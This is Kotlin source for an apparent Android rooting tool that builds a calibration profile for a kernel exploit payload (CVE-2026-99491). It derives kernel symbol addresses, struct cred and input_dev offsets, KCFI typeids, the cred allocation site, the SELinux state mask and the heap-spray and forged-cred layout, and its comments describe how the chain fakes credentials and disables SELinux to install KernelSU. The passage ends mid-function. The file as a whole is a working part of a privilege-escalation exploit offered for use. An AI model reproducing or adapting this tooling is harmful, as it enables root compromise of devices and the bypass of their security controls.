package com.uhidroot.app.calib

/**
 * 9.353：把一台内核的 BTF + kallsyms 折成 EK-W1（CVE-2026-99491）payload 直接能吃的 profile JSON。
 *
 * 为什么需要它：payload 的 profile 是 105 个键的扁平 JSON，其中 8 个是符号地址、三十多个是结构体偏移、
 * 还有 cred 分配点的低 21 位与 cap 位图。这些值过去全部写死在 assets/payload/wacom/profile-6.6.json 里，
 * 只对 g554929766a0d 那一颗成立 —— 换一颗同族内核（比如 ga812a1946391）就得手工抄常量。
 * 标定页现在自己算：BTF 给结构体偏移，kallsyms 给符号地址，镜像里的 cap_last_cap 变量给 cap 位图，
 * prepare_creds 里的第一条 BL 给 cred 分配点。模板只提供键序、键名、引号风格和那些推不出来的东西
 * （uhid oracle 槽位、spray 参数、包名/路径等）。
 *
 * 三条纪律：
 *   1. 只改模板里已经存在的键，绝不新增键（payload 的 profile_validate 对未知键沉默，
 *      但缺一个已知键就直接 missing profile key 退出）。
 *   2. 推不出来的值保留模板原值并写 note —— 不猜。
 *   3. 出厂前跑一遍 [validate]，把 payload 侧 profile_validate 的硬条件在 App 里先过一遍，
 *      这样「标定成功但一跑就被拒」不会发生。
 */
internal object WacomCalib {

    /**
     * 与内核**无关**的键：值来自用户态约定、我们自己的缓冲区布局或常量，
     * 复制到别的内核家族也依然正确。逐条写明理由 —— 不写理由的键不允许进这张表。
     *
     *  ksu_*        KernelSU 的安装路径/名称，用户态约定
     *  pm_*         PackageManager binder 接口常量
     *  cve          标记串
     *  selinux_shell_domain  固定为 u:r:shell:s0
     *  c_off_*      锚点 input_buf 内部的自定义布局（我们自己规定的偏移）
     *  verified     存档簿记，不参与运行
     *  spray_*      逐设备实测的喷射几何（经验值，不是结构体偏移；改内核不会自动失效，
     *               但换设备必须重新标定，故不属于"从 6.6 抄来的结构值"）
     */
    val KERNEL_INDEPENDENT: Set<String> = setOf(
        "cve", "verified", "selinux_shell_domain",
        "c_off_h", "c_off_p", "c_off_d", "c_off_e", "c_off_scratch",
        "ksu_workdir", "ksu_manager", "ksu_module_name", "ksu_ksud_name",
        "ksu_ksud_path", "ksu_ksu_bin_dir", "ksu_modules_dir",
        "ksu_lib_subpath", "ksu_lib_subpath_v8a", "ksu_manager_apk_root",
        "pm_service", "pm_interface", "pm_binder_lib", "pm_user_id",
        "pm_txn_get_package_info", "pm_txn_get_application_info",
        "spray_len", "spray_count", "spray_skb_req", "spray_burst_step",
        "spray_burst_min", "spray_pairs", "spray_cpu", "spray_fill",
        "spray_wait_ms", "spray_spread_ms", "spray_hold_wait_ms",
        "spray_trigger_rounds", "spray_respray_rounds",
        /* input_handle_events_off / input_handler_event_off 走 aliasSoft/offSoft，
         * 结构体里找不到该字段时（6.12 改名）保留模板值，也属于预期行为。 */
        "input_handle_events_off", "input_handler_event_off",
    )

    /**
     * KCFI typeid —— **必须按内核实测，不能从模板继承**。
     *
     * 旧注释断言"KCFI typeid 是函数原型的哈希，原型不变则跨版本稳定，6.1 与 6.6
     * 实测相同，所以从模板继承正确"。前半句对，后半句的推论错：原型不变只保证
     * **同一原型**的哈希稳定，而 6.18 的 input 子系统重构了调用链，函数原型本身
     * 变了。
     *
     * 反汇编实测（llvm-objdump，序列为 ldur w16,[x8,#-4] / movk w17,#lo /
     * movk w17,#hi,lsl #16 / cmp / brk #0x8228）：
     *
     * | 内核 | kcfi_handle_events | kcfi_handler_event |
     * |---|---|---|
     * | 6.1.118-g1b63040d0a34 | 0xc9803d90 (3380624784) | 0xf756b983 (4149655939) |
     * | 6.6.118-g9bc34d5b0c79 | 0xc9803d90 (3380624784) | 0xf756b983 (4149655939) |
     * | 6.12.23 / .38 / .58 / .69 | 0xb87c5ccb (3095157963) | 0x76675260 (1986482784) |
     * | 6.18.21-g7fcbffcad3e1 | 0xb87c5ccb (3095157963) | 0x76675260 (1986482784) |
     *
     * 6.12 四个 minor（23/38/58/69，各取一个 build 反汇编）给出**同一对**值，
     * 且与 6.18 相同 —— 这两代的 `input_pass_values` /
     * `input_handle_events_default` 调用点形态逐字节同构：
     *
     *     ldr x8, [x0, #0x28]        ; handle->handle_events
     *     ldur w16, [x8, #-0x4]
     *     movk w17, #0x5ccb / #0xb87c, lsl #16   -> 0xb87c5ccb
     *
     *     ldr w3, [x20, #0x4]         ; handler->event 的参数装载
     *     ldur w16, [x8, #-0x4]
     *     movk w17, #0x5260 / #0x7667, lsl #16   -> 0x76675260
     *
     * 6.18 的两个值与 Yunnijian 的实测档逐字一致（其 6.18.21 档
     * kcfi_handle_events=3095157963 / kcfi_handler_event=1986482784），并且
     * 0xb87c5ccb 作为字面量出现在 input_handle_events_default 之前的 4 字节
     * （0xe1e108: b87c5ccb），交叉印证。
     *
     * 6.1/6.6 的归属依据调用点形态（与 6.18 同构）：
     *
     * - `kcfi_handle_events` = `input_pass_values` 里 `handle->handle_events`
     *   那次间接调用（6.1 @0x5a10d4：紧跟 `ldr x8,[xN,#0x28]` 之后、`blr x8` 之前）。
     * - `kcfi_handler_event` = `input_handle_events_default` 里
     *   `handler->event` 那次（6.1 @0x5a114c：紧跟 `ldr x9,[x28,#0x8]`、
     *   参数从 `ldrh w1/w2` + `ldr w3` 装载，与 6.18 @0xe1e158 同构）。
     *
     * **注意 6.6 模板原值 `kcfi_handle_events=3915957743 (0xe968c5ef)` 在
     * 6.1/6.6/6.18 三代反汇编里都不存在** —— 它是错的，标定器现在按实测覆盖。
     * `kcfi_handler_event=4149655939 (0xf756b983)` 则三代里 6.1/6.6 都有
     * （6.1 共 8 处、6.6 共 2 处），是对的。
     *
     * 注意：tool 目前只把这两个键解析进结构体、**不参与任何逻辑**，所以写错不会
     * 让 6.6 崩。但 6.12/6.18 一旦启用 KCFI 校验的链，它们就是硬约束。
     */
    val KCFI_BY_FAMILY: Map<String, Pair<Long, Long>> = mapOf(
        // family -> (kcfi_handle_events, kcfi_handler_event)
        "6.1" to (0xc9803d90L to 0xf756b983L),
        "6.6" to (0xc9803d90L to 0xf756b983L),
        "6.12" to (0xb87c5ccbL to 0x76675260L),
        "6.18" to (0xb87c5ccbL to 0x76675260L),
    )

    /** 由 release 取内核家族（"6.18.21-android17-…" → "6.18"）。 */
    private fun familyOf(release: String): String? {
        val ver = release.substringBefore('-')
        val parts = ver.split('.')
        if (parts.size < 2) return null
        val maj = parts[0].toIntOrNull() ?: return null
        val min = parts[1].toIntOrNull() ?: return null
        return "$maj.$min"
    }

    /** 结果：[json] 是可直接下发的 profile，[problems] 非空即不合格。 */
    data class Built(
        val json: String,
        val derived: Int,
        val problems: List<String>,
        val notes: List<String>,
    ) {
        val ok: Boolean get() = problems.isEmpty()
    }

    /** profile 的 sym_* 键 ←→ kallsyms 里的名字（第一个命中即用）。 */
    private val SYM_KEYS: Map<String, List<String>> = linkedMapOf(
        "sym_uhid_worker" to listOf("uhid_device_add_worker", "uhid_add_worker"),
        "sym_inject_event" to listOf("input_inject_event"),
        "sym_selinux_state" to listOf("selinux_state"),
        "sym_init_cred" to listOf("init_cred"),
        "sym_per_cpu_offset" to listOf("__per_cpu_offset"),
        "sym_runqueues" to listOf("runqueues"),
        "sym_input_dev_list" to listOf("input_dev_list"),
        // 6.1/6.6 只有 input_handle_event；6.12/6.18 另有两个 *_events_default 变体。
        "sym_ihe_default" to listOf("input_handle_events_default", "input_handle_event_default", "input_handle_event"),
    )

    /** cred 分配点的目标函数：prepare_creds 里 BL 到其中任意一个，返回地址就定了 site。 */
    private val ALLOC_SYMS = listOf(
        "kmem_cache_alloc",
        "kmem_cache_alloc_noprof",
        "kmem_cache_zalloc",
        "kmem_cache_alloc_trace",
        "kmem_cache_alloc_trace_noprof",
        "__kmem_cache_alloc_node",
    )

    /** JSON 里引号的字面量，避开各层转义地狱。 */
    private val Q: String = 34.toChar().toString()

    /** 只放行 json 字符串里安全可见的字符：release 串、label 这类值都来自内核镜像，不能带引号反斜杠。 */
    private fun printable(v: String): String = v.filter {
        it.isLetterOrDigit() || it == 46.toChar() || it == 45.toChar() || it == 95.toChar() ||
            it == 43.toChar() || it == 32.toChar() || it == 58.toChar() || it == 47.toChar() ||
            it == 40.toChar() || it == 41.toChar() || it == 64.toChar() || it == 94.toChar()
    }

    /**
     * 组 profile。
     *
     * @param template assets 里那份 profile-6.6.json 的原文（键序、缩进、引号风格都从它继承）
     * @param release  boot 里读到的内核版本串（payload 用 uname() 全串比较，必须一模一样）
     * @param image    kernel 段的原始字节（file_off = va - relativeBase）
     * @param symbols  kallsyms 结果（名字 -> 绝对地址）
     * @param btf      镜像内嵌 BTF；null 时结构体偏移无从推导，直接不合格
     * @param credSiteOverride 高级面板手填的 cred 分配点低 21 位，非 0 时优先
     */
    fun build(
        template: String,
        release: String,
        pageSize: Int,
        image: ByteArray,
        relativeBase: Long,
        symbols: Map<String, Long>,
        btf: Btf?,
        credSiteOverride: Int = 0,
        /* 本项目的 tool 以 CVE99491_SPRAY_UDP=1 运行：几何规则是 spray_len + 48 >= input_dev_size。 */
        udpSpray: Boolean = true,
    ): Built {
        val parsed = entries(template)
        if (parsed.isEmpty()) {
            return Built(template, 0, listOf("template is not a flat JSON object"), emptyList())
        }
        val problems = ArrayList<String>()
        val notes = ArrayList<String>()
        val old = LinkedHashMap<String, String>()
        for (e in parsed) if (!old.containsKey(e.key)) old[e.key] = e.token
        val next = LinkedHashMap<String, String>()

        fun put(key: String, token: String) {
            if (!old.containsKey(key)) {
                problems.add("template is missing key " + key)
                return
            }
            next[key] = token
        }

        fun putNum(key: String, v: Long) = put(key, v.toString())

        fun putStr(key: String, v: String) = put(key, Q + printable(v) + Q)

        fun putHex(key: String, v: Long) = put(key, Q + "0x" + java.lang.Long.toHexString(v) + Q)

        // ---- 与内核无关的身份字段 ----------------------------------------------
        putNum("format", 1)
        putStr("arch", "arm64")
        putNum("page_size", pageSize.toLong())
        if (release.isBlank() || release == "?") {
            problems.add("kernel release string is empty; the payload compares uname() exactly")
        } else {
            putStr("release", release)
            putStr("label", "in-app " + release.take(64))
            /* KCFI typeid 按家族取实测值（见 [KCFI_BY_FAMILY]）。旧实现只在
             * release 与模板不同时打一条"从模板继承，请自行核对"的 note —— 那正是
             * 6.18 会拿到 6.6 typeid 的原因。 */
            val fam = familyOf(release)
            val kcfi = KCFI_BY_FAMILY[fam]
            if (kcfi != null) {
                putNum("kcfi_handle_events", kcfi.first)
                putNum("kcfi_handler_event", kcfi.second)
                notes.add(
                    "kcfi typeids set from the measured " + fam +
                        " table (handle_events=" + kcfi.first +
                        ", handler_event=" + kcfi.second + ")",
                )
            } else {
                problems.add(
                    "no measured KCFI typeids for kernel family " + (fam ?: "?") +
                        "; add them to KCFI_BY_FAMILY from a disassembly of " + release,
                )
            }
        }

        // ---- 符号地址：kallsyms ------------------------------------------------
        for ((key, names) in SYM_KEYS) {
            var addr = 0L
            for (n in names) {
                val v = symbols[n] ?: 0L
                if (v != 0L) {
                    addr = v
                    break
                }
            }
            if (addr == 0L) {
                problems.add("symbol " + names[0] + " not in kallsyms (needed for " + key + ")")
            } else {
                putHex(key, addr)
            }
        }

        // ---- 结构体偏移：BTF ---------------------------------------------------
        if (btf == null) {
            problems.add("this image carries no BTF: struct offsets cannot be derived")
        } else {
            fun size(struct: String, key: String) {
                val v = btf.sizeOf(struct)
                if (v == null) problems.add("BTF has no struct " + struct + " (needed for " + key + ")")
                else putNum(key, v.toLong())
            }

            fun off(struct: String, member: String, key: String) {
                val v = btf.memberOffset(struct, member)
                if (v == null) problems.add("BTF " + struct + "." + member + " missing (needed for " + key + ")")
                else putNum(key, v.toLong())
            }

            /** 老内核可能连这个成员都没有（比如 6.6 加了 inhibited），缺了就保留模板值。 */
            /** 6.12 起部分成员改名（events -> handle_events），两个名字都认，都没有才退回模板值。 */
            fun aliasSoft(struct: String, a: String, b: String, key: String) {
                val v = btf.memberOffset(struct, a) ?: btf.memberOffset(struct, b)
                if (v == null) notes.add("BTF " + struct + "." + a + "/" + b + " missing; template value kept for " + key)
                else putNum(key, v.toLong())
            }

            fun offSoft(struct: String, member: String, key: String) {
                val v = btf.memberOffset(struct, member)
                if (v == null) notes.add("BTF " + struct + "." + member + " missing; template value kept for " + key)
                else putNum(key, v.toLong())
            }

            size("cred", "cred_req")
            size("cred", "cred_bytes")
            off("cred", "uid", "cred_uid_off")
            off("cred", "euid", "cred_euid_off")
            off("cred", "securebits", "cred_securebits_off")
            off("cred", "cap_permitted", "cred_cap_permitted_off")
            off("cred", "cap_effective", "cred_cap_effective_off")
            off("cred", "cap_bset", "cred_cap_bset_off")
            off("cred", "security", "cred_security_off")
            off("cred", "user", "cred_user_off")
            off("cred", "user_ns", "cred_user_ns_off")
            off("cred", "rcu", "cred_rcu_off")
            // 6.13 changed struct rcu_head to struct callback_head; the header type is what the
            // kernel actually embeds, so look for both names before falling back.
            val rcu = btf.sizeOf("rcu_head") ?: btf.sizeOf("callback_head")
            if (rcu != null) putNum("cred_rcu_size", rcu.toLong())
            else notes.add("BTF has no rcu_head/callback_head; template value kept for cred_rcu_size")

            off("task_struct", "cred", "ts_off_cred")
            off("task_struct", "real_cred", "ts_off_real_cred")
            off("task_struct", "comm", "ts_off_comm")
            off("rq", "curr", "rq_off_curr")
            off("rq", "idle", "rq_off_idle")

            size("input_dev", "input_dev_size")
            off("input_dev", "evbit", "input_dev_evbit_off")
            off("input_dev", "swbit", "input_dev_swbit_off")
            off("input_dev", "grab", "input_dev_grab_off")
            off("input_dev", "event_lock", "input_dev_event_lock_off")
            off("input_dev", "num_vals", "input_dev_num_vals_off")
            off("input_dev", "max_vals", "input_dev_max_vals_off")
            off("input_dev", "vals", "input_dev_vals_off")
            off("input_dev", "absbit", "input_dev_absbit_off")
            off("input_dev", "absinfo", "input_dev_absinfo_off")
            offSoft("input_dev", "event", "input_dev_event_off")
            // 内核里叫 h_list（list_head），个别构建裁成 hlist，两种名字都认。
            val hl = btf.memberOffset("input_dev", "h_list") ?: btf.memberOffset("input_dev", "hlist")
            if (hl == null) problems.add("BTF input_dev.h_list missing (needed for input_dev_hlist_off)")
            else putNum("input_dev_hlist_off", hl.toLong())
            offSoft("input_dev", "inhibited", "input_dev_inhibited_off")
            off("input_dev", "id", "input_dev_id_off")
            off("input_dev", "node", "input_dev_node_off")

            // ---- selinux_state 头 4 字节：enforcing / initialized 的真正字节偏移 ------
            // 旧版从模板继承（enforcing=0 / initialized=1）；6.1 有 checkreqprot，
            // initialized 落在 2，继承值就会指错成员。
            offSoft("selinux_state", "enforcing", "selinux_enforcing_off")
            offSoft("selinux_state", "initialized", "selinux_initialized_off")

            // ---- uhid UAPI 缓冲：input_buf 起点按结构布局走，不是常量 ------------------
            // 实测（6.6.118 / 6.1.157 一致）：offsetof(uhid_device, input_buf) = 80，
            // data_off = +6，serial_read_base = +8。
            val inputBuf = btf.memberOffset("uhid_device", "input_buf")
            if (inputBuf != null) {
                putNum("uhid_input_buf_data_off", (inputBuf + 6).toLong())
                putNum("uhid_serial_read_base_off", (inputBuf + 8).toLong())
            } else {
                /* 这两项是"同 UAPI 但结构布局随代次漂移"的字段：
                 * 6.6 系 input_buf=80 → 86/88；6.18 系 input_buf=72 → 78/80。
                 * 若 BTF 里没有该成员，沿用模板值会在换代内核上静默失配，必须报错而不是记一笔 note。 */
                problems.add("BTF uhid_device.input_buf missing; cannot derive uhid_input_buf_data_off (template value may be from another kernel generation)")
            }

            size("input_absinfo", "absinfo_size")
            size("input_handle", "input_handle_size")
            off("input_handle", "dev", "input_handle_dev_off")
            off("input_handle", "handler", "input_handle_handler_off")
            // 6.12 renamed input_handle.events to handle_events (see upstream adapt.py).
            aliasSoft("input_handle", "events", "handle_events", "input_handle_events_off")
            offSoft("input_handler", "event", "input_handler_event_off")

            // ---- uhid_device 的几何：以前这一组是 6.6 模板里的常量，从不重算 ----
            // 9.419：泄漏/写入全落在 struct uhid_device 的成员偏移上，必须按本机 BTF 推：
            //   uhid_waitq_self      = offsetof(uhid_device, waitq) + offsetof(wait_queue_head, head)
            //                          （init_waitqueue_head() 让 head.next/prev 自指，泄漏到的 32 位
            //                            正好是 base + 这个偏移，所以它是整条链的定锚点）
            //   uhid_outq_off        = 类型为 struct uhid_event * 的那个成员的偏移（disarm 写 8 个零 = 置 NULL）
            //   uhid_waitq_head_off  = outq 前一格（payload 在这里写 p0 的低 32 位，和 pchain_read64 的 -2 同源）
            //   uhid_worker_off      = 内嵌 struct work_struct 的偏移
            //   uhid_worker_func_off = uhid_worker_off + offsetof(work_struct, func)（泄漏到的函数指针 = uhid_worker）
            val ud = btf.struct("uhid_device")
            if (ud == null) {
                notes.add("BTF has no struct uhid_device; uhid_* kept from the template")
            } else {
                val waitq = ud.members.firstOrNull { m ->
                    val t = btf.strip(m.typeId)
                    t != null && t.kind == 4 && t.name == "wait_queue_head"
                } ?: ud.members.firstOrNull { it.name == "waitq" }
                val headOff = btf.memberOffset("wait_queue_head", "head")
                if (waitq != null && headOff != null) {
                    putNum("uhid_waitq_self", (waitq.byteOffset + headOff).toLong())
                } else {
                    notes.add("uhid_device.waitq / wait_queue_head.head not in BTF; template value kept for uhid_waitq_self")
                }

                val outq = ud.members.firstOrNull { btf.pointedName(it.typeId) == "uhid_event" }
                    ?: ud.members.firstOrNull { it.name == "outq" }
                if (outq != null) {
                    putNum("uhid_outq_off", outq.byteOffset.toLong())
                    putNum("uhid_waitq_head_off", (outq.byteOffset - 4).toLong())
                } else {
                    notes.add("uhid_device has no struct uhid_event * member; template value kept for uhid_outq_off")
                }


                /* rd_data：UHID_CREATE2 用 kmemdup(rd_data, rd_size) 独立分配的
                 * 4 KiB 缓冲（内容 100% 由用户的 report descriptor 提供）。
                 * 把它当伪 cred 的宿主，就不必再用 cred-2 的偏移技巧。 */
                val rdd = ud.members.firstOrNull { it.name == "rd_data" }
                    ?: ud.members.firstOrNull { m ->
                        val pn = btf.pointedName(m.typeId)
                        pn == "u8" || pn == "unsigned char" || pn == "char"
                    }
                if (rdd != null) {
                    putNum("uhid_rd_data_off", rdd.byteOffset.toLong())
                } else {
                    notes.add("uhid_device.rd_data not in BTF; template value kept for uhid_rd_data_off")
                }

                val worker = ud.members.firstOrNull { m ->
                    val t = btf.strip(m.typeId)
                    t != null && t.kind == 4 && t.name == "work_struct"
                } ?: ud.members.firstOrNull { it.name == "worker" }
                if (worker != null) {
                    putNum("uhid_worker_off", worker.byteOffset.toLong())
                    val funcOff = btf.memberOffset("work_struct", "func")
                    if (funcOff != null) {
                        putNum("uhid_worker_func_off", (worker.byteOffset + funcOff).toLong())
                    } else {
                        notes.add("work_struct.func not in BTF; template value kept for uhid_worker_func_off")
                    }
                } else {
                    notes.add("uhid_device has no struct work_struct member; template value kept for uhid_worker_off")
                }

                // 重算出来的值与模板不一样时，必须明说（这正是 6.12 那条自我检查的由来）。
                for (k in UHID_KEYS) {
                    val a = old[k]?.let { numOf(it) } ?: continue
                    val b = next[k]?.let { numOf(it) } ?: continue
                    if (a != b) {
                        notes.add("recomputed " + k + " = " + b + " (the 6.6 template said " + a + ")")
                    }
                }
            }
        }

        // ---- 符号基址约定自检 --------------------------------------------------
        // 镜像里的 kallsyms 是以 relativeBase 为基的；模板可能用另一套基址（差 0x07800000），
        // 混用不会报任何错但会系统性偏移。落值后立刻验证每个 sym_* 都落在镜像窗口内。
        val winLo = relativeBase - 0x2000000L
        val winHi = relativeBase + image.size + 0x2000000L
        for ((k, tok) in next) {
            if (!k.startsWith("sym_")) continue
            val v = numOf(tok) ?: continue
            if (v < winLo || v > winHi) {
                problems.add(
                    k + " = 0x" + java.lang.Long.toHexString(v) + " falls outside the kernel image window" +
                        " (base 0x" + java.lang.Long.toHexString(relativeBase) + "): relative-base convention mismatch",
                )
            }
        }

        // ---- cap 位图：内核里的 cap_last_cap 变量就是答案（不是编译期常量表） -----
        val capVa = symbols["cap_last_cap"] ?: 0L
        if (capVa == 0L) {
            problems.add("symbol cap_last_cap not in kallsyms")
        } else {
            val fo = capVa - relativeBase
            val n = if (fo >= 0 && fo + 4 <= image.size) image.u32le(fo.toInt()) else -1
            if (n < 1 || n > 62) {
                problems.add("cap_last_cap at 0x" + java.lang.Long.toHexString(capVa) + " reads " + n + ", expected 1..62")
            } else {
                putNum("cap_last_cap", n.toLong())
                putNum("cap_full_mask", (1L shl (n + 1)) - 1)
            }
        }

        // ---- cred 分配点：prepare_creds 里第一条 BL -> kmem_cache_alloc*，取 pc+4 低 21 位 ---
        val site = if (credSiteOverride != 0) credSiteOverride else credAllocSite(image, relativeBase, symbols)
        if (site == 0) {
            // ThinLTO 把 cred_jar 的 slab 分配内联进 prepare_creds 时，函数里没有 BL 形状可言。
            // 这不是致命错误：oracle 关掉，链路退到确定性回收（6.6 真机每次也是这条路）。
            putNum("cred_site_low21", 0L)
            notes.add("cred alloc site not found (slab path inlined); the kmem oracle stays off and the chain falls back to deterministic reclaim")
        } else {
            putNum("cred_site_low21", site.toLong())
            if (credSiteOverride != 0) notes.add("cred_site_low21 taken from the advanced field")
        }

        // OnePlus bring-up: c_off_fake comes from the template, but the forged cred blob has to
        // start 8-byte aligned inside the anchor page: (data_off + c_off_fake) % 8 == 0.
        // The Honor template ships data_off=86 / c_off_fake=3000 -> 3086 (misaligned); atomic ops
        // on cred->usage then corrupt the slab and the device dies a minute later.
        val doffRaw = next["uhid_input_buf_data_off"] ?: old["uhid_input_buf_data_off"]
        val fakeRaw = next["c_off_fake"] ?: old["c_off_fake"]
        val doffV = doffRaw?.trim()?.toLongOrNull()
        val fakeV = fakeRaw?.trim()?.toLongOrNull()
        if (doffV != null && fakeV != null) {
            val fixed = fakeV + (8 - (doffV + fakeV) % 8) % 8
            /* Always put, even when unchanged: the "derived from this kernel"
             * audit below treats a key missing from [next] as "still provided by
             * the template", and a correctly-aligned template value would then be
             * reported as an un-derived kernel-dependent key. */
            put("c_off_fake", fixed.toString())
            if (fixed != fakeV)
                notes.add("c_off_fake realigned from " + fakeV + " to " + fixed)
        }

        /* tool 的配置档校验要求存在 verified 键（缺失会 rc=2："missing profile key: verified"），
         * 它只是"曾在一台真机上跑通"的记录，不参与本 App 的逻辑，也不在界面显示。 */

        /* selinux_restore_value = “把 initialized 字节置 1” 的位掩码，必须随 initialized
         * 所在的字节偏移走：6.6（initialized=+1）是 0x100；6.1 的 selinux_state 里
         * +1 是 checkreqprot、initialized 在 +2，所以必须是 0x10000。
         * 模板里写死 256 会让 6.1 的 initialized 永远为 0 —— 内核随后在
         * security_context_to_sid_core() 里回退成 SECINITSID_KERNEL，setcon 静默失败
         * （write 返回长度、attr/current 仍是 kernel）。现场就是这样。 */
        run {
            val iniRaw = next["selinux_initialized_off"] ?: old["selinux_initialized_off"]
            val iniV = iniRaw?.trim()?.toLongOrNull()
            if (iniV != null && iniV >= 0 && iniV <= 3) {
                val want = 1L shl (8 * iniV.toInt())
                val cur = (next["selinux_restore_value"] ?: old["selinux_restore_value"])
                    ?.trim()?.toLongOrNull()
                /* Always put: see the c_off_fake comment. */
                put("selinux_restore_value", want.toString())
                if (cur != want) {
                    notes.add(
                        "selinux_restore_value realigned " + cur + " -> " + want +
                            " (initialized is byte " + iniV + " of selinux_state)"
                    )
                }
            }
        }

        next["verified"] = "0"
        val json = render(template, next)
        // 报告「用镜像算出来并写回去的键数」。同一颗内核常常与模板逐字一致，
        // 那也是 60 来个键都重新验过一遍，不能显示成 1。
        val derived = next.size
        /* 内核独立化：列出**没有**从本内核派生、仍由模板提供的键。
         * 这些是"跑错档"的温床（历史上 6.12/6.18 的整个模板就是 6.6 的克隆）。
         * 现在只报告；等白名单（内核无关键）建立后再升级为硬失败。 */
        run {
            val fromTemplate = (entries(template).map { it.key }.toSet() - next.keys) - KERNEL_INDEPENDENT
            /* 硬失败：任何"内核相关却仍由模板兜底"的键都不允许通过。
             * 这正是"跑错档"的根源（历史上 6.12/6.18 整份模板都是 6.6 的克隆）。 */
            if (fromTemplate.isNotEmpty())
                problems.add("kernel-dependent keys not derived from this kernel: " +
                    fromTemplate.sorted().joinToString(","))
            else
                notes.add("all kernel-dependent keys derived (" + KERNEL_INDEPENDENT.size +
                    " keys are kernel-independent by design)")
        }
        var changed = 0
        for ((k, v) in next) if (old[k] != v) changed++
        val merged = ArrayList<String>(problems)
        merged.addAll(validate(json, udpSpray))
        if (changed < derived) notes.add("" + changed + " of " + derived + " keys differ from the template")
        return Built(json, derived, merged.distinct(), notes.distinct())
    }

    /** 9.419：这几个键必须按本机 BTF 重算，不能继续吃模板值。 */
    private val UHID_KEYS = listOf(
        "uhid_waitq_self",
        "uhid_waitq_head_off",
        "uhid_outq_off",
        "uhid_worker_off",
        "uhid_worker_func_off",
    )

    /** payload 的 profile_validate 会为这些字符串逐个报 missing profile key。 */
    private val REQUIRED_STRINGS = listOf(
        "cve",
        "ksu_manager",
        "ksu_manager_apk_root",
        "ksu_workdir",
        "ksu_module_name",
        "ksu_ksud_name",
        "ksu_ksud_path",
        "ksu_ksu_bin_dir",
        "ksu_modules_dir",
        "ksu_lib_subpath",
        "ksu_lib_subpath_v8a",
    )

    /**
     * 与 payload 的 `profile_validate` 等价的硬条件。
     *
     * 那边是 C 里的 if 链，任何一条不过都只打一行 `invalid profile key` 就把 uid=0 子进程退掉；
     * 这里提前跑一遍，标定页就能直接说「合格 / 不合格 + 哪一条」。
     */
    fun validate(json: String, udpSpray: Boolean = false): List<String> {
        val parsed = entries(json)
        if (parsed.isEmpty()) return listOf("profile is not a flat JSON object")
        val m = LinkedHashMap<String, String>()
        for (e in parsed) if (!m.containsKey(e.key)) m[e.key] = e.token
        val p = ArrayList<String>()

        fun num(key: String): Long? = m[key]?.let { numOf(it) }

        fun need(key: String): Long {
            val v = num(key)
            if (v == null) p.add("missing or non-numeric: " + key)
            return v ?: 0L
        }

        fun text(key: String): String {
            val v = unquote(m[key] ?: "").trim()
            if (v.isEmpty()) p.add("missing string: " + key)
            return v
        }

        fun inRange(key: String, v: Long, lo: Long, hi: Long) {
            if (v < lo || v > hi) p.add(key + " must be " + lo + ".." + hi + " (got " + v + ")")
        }

        /** 字段必须整块落在 [limit] 之内（越界就是写到别人头上）。 */
        fun fits(key: String, width: Long, limit: Long) {
            val v = need(key)
            if (v < 0 || v + width > limit) {
                p.add(key + " does not fit: offset " + v + " + width " + width + " > " + limit)
            }
        }

        if (need("format") != 1L) p.add("format must be 1")
        val arch = text("arch")
        if (arch.isNotEmpty() && arch != "arm64" && arch != "aarch64") p.add("arch must be arm64 or aarch64")
        inRange("page_size", need("page_size"), 4096, 65536)
        text("release")

        // cred：每个字段都得落在 cred 里面
        val credBytes = need("cred_bytes")
        inRange("cred_bytes", credBytes, 1, 256)
        fits("cred_uid_off", 4, credBytes)
        fits("cred_euid_off", 4, credBytes)
        fits("cred_securebits_off", 4, credBytes)
        fits("cred_cap_permitted_off", 8, credBytes)
        fits("cred_cap_effective_off", 8, credBytes)
        fits("cred_cap_bset_off", 8, credBytes)
        fits("cred_security_off", 8, credBytes)
        fits("cred_user_off", 8, credBytes)
        fits("cred_user_ns_off", 8, credBytes)
        fits("cred_rcu_off", need("cred_rcu_size"), credBytes)

        // 三块伪造区都在 4096 B 的 anchor 里
        val devSize = need("input_dev_size")
        if (need("c_off_d") + devSize > 4096) p.add("c_off_d + input_dev_size runs past the 4096 B anchor")
        if (need("c_off_e") + 16 > 4096) p.add("c_off_e + input_handle runs past the 4096 B anchor")
        if (need("c_off_fake") + credBytes > 4096) p.add("c_off_fake + cred_bytes runs past the 4096 B anchor")

        // anchor 页内各区域必须互不重叠。
        // 旧版只验"各自不越 4096"：本机模板 c_off_d + input_dev_size 正好等于 c_off_e（余量 0），
        // 任何 input_dev_size 变大的内核都会静默把伪造 input_dev 压到 e 区上。
        run {
            val hOff = need("c_off_h")
            val pOff = need("c_off_p")
            val dOff = need("c_off_d")
            val eOff = need("c_off_e")
            val sOff = need("c_off_scratch")
            val fOff = need("c_off_fake")
            val regions = listOf(
                Triple("c_off_h", hOff, hOff + need("input_handle_size")),
                Triple("c_off_p", pOff, dOff),
                Triple("c_off_d", dOff, dOff + devSize),
                Triple("c_off_e", eOff, eOff + 16),
                Triple("c_off_scratch", sOff, fOff),
                Triple("c_off_fake", fOff, fOff + credBytes),
            )
            for (i in regions.indices) {
                for (j in i + 1 until regions.size) {
                    val a = regions[i]
                    val b = regions[j]
                    if (a.second < b.third && b.second < a.third) {
                        p.add(a.first + " region overlaps " + b.first + " region")
                    }
                }
            }
        }

        // input_dev / input_handle 各字段宽度
        fits("input_dev_evbit_off", 8, devSize)
        fits("input_dev_swbit_off", 8, devSize)
        fits("input_dev_grab_off", 8, devSize)
        fits("input_dev_event_lock_off", 4, devSize)
        fits("input_dev_num_vals_off", 4, devSize)
        fits("input_dev_max_vals_off", 4, devSize)
        fits("input_dev_vals_off", 8, devSize)
        fits("input_dev_absbit_off", 8, devSize)
        fits("input_dev_absinfo_off", 8, devSize)
        fits("input_dev_event_off", 8, devSize)
        fits("input_dev_hlist_off", 16, devSize)
        fits("input_dev_inhibited_off", 1, devSize)
        fits("input_dev_id_off", 8, devSize)
        fits("input_dev_node_off", 16, devSize)
        /* 审计发现这三键从未被 validate 命名：用户导入档带错值仍会被判"合格"，
         * 失败现场无法归因。这里补上范围检查。 */
        /* selinux_restore_value 是位掩码语义（内置档为 256），这里只校验存在且为合法无符号 32 位 */
        inRange("selinux_restore_value", need("selinux_restore_value"), 0, 0xFFFF_FFFFL)
        inRange("kcfi_handle_events", need("kcfi_handle_events"), 0, 0xFFFF_FFFFL)
        inRange("kcfi_handler_event", need("kcfi_handler_event"), 0, 0xFFFF_FFFFL)
        val hSize = need("input_handle_size")
        fits("input_handle_dev_off", 8, hSize)
        fits("input_handle_handler_off", 8, hSize)
        fits("input_handle_events_off", 8, hSize)

